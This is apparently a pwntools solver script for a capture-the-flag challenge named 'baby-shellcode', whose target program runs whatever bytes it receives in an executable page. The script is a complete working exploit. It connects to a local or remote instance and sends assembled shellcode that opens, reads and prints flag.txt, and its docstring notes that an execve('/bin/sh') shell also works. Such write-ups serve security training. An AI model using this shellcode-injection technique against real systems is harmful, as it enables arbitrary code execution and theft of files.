#!/usr/bin/env python3
"""Solver for baby-shellcode.

The program mmaps an RWX page, reads up to 0x1000 bytes into it, and jumps
there. There is no seccomp filter, so the shellcode can simply open the flag
file, read it, and write it back to us (an execve("/bin/sh") shell works too).

Usage:
    python3 solve.py                 # local: ./main in the current directory
    python3 solve.py HOST PORT       # remote instance
"""

import sys

from pwn import ELF, asm, context, process, remote, shellcraft

context.arch = "amd64"


def start():
    if len(sys.argv) >= 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(ELF("./main").path)


def main():
    io = start()
    io.recvuntil(b"> ")

    sc = shellcraft.open("flag.txt")
    sc += shellcraft.read("rax", "rsp", 0x60)
    sc += shellcraft.write(1, "rsp", 0x60)
    sc += shellcraft.exit(0)
    io.send(asm(sc))

    print(io.recvall(timeout=3).decode(errors="replace").strip())


if __name__ == "__main__":
    main()
